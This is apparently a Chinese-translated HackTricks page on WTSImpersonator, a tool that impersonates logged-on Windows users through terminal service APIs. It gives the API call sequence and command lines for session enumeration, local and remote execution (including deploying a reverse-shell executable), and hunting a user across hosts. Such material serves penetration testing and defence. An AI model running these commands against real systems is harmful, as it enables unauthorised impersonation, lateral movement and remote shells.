# <span class="translation-source-anchor" id="wts-impersonator"></span>WTS 身份冒充工具

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator** 由 Omri Baso 编写，它通过 `\\pipe\LSM_API_service` RPC 命名管道调用 Windows 终端服务 API，以枚举已登录的会话，并使用选定用户的令牌启动进程。它支持本地枚举和执行，以及基于远程服务的工作流。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>核心功能

其本地执行流程使用以下 API 调用序列：<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>模块与用法

- **枚举用户：** 该工具可以枚举本地主机或远程主机上的会话。

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - 远程枚举时，指定 IP 地址或主机名：
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **执行命令：** `exec` 和 `exec-remote` 模块需要在服务上下文中运行。Microsoft 文档指出，调用方必须以 `LocalSystem` 身份运行并拥有 `SE_TCB_NAME` 特权，才能调用 `WTSQueryUserToken`。<sup>[[2]](#references)</sup>

  - 本地命令执行：
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - 可以使用 PsExec 启动 `LocalSystem` 命令提示符进行测试：
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **远程命令执行：** 远程模式会以类似 PsExec 的工作流在目标主机上创建服务，因此需要拥有安装和启动该服务的权限。<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **用户查找：** `user-hunter` 模块会搜索主机列表，查找指定用户的会话，并尝试在该会话上下文中执行所提供的程序。<sup>[[1]](#references)</sup>
  - 用法示例：
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft：`WTSQueryUserToken` 函数](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
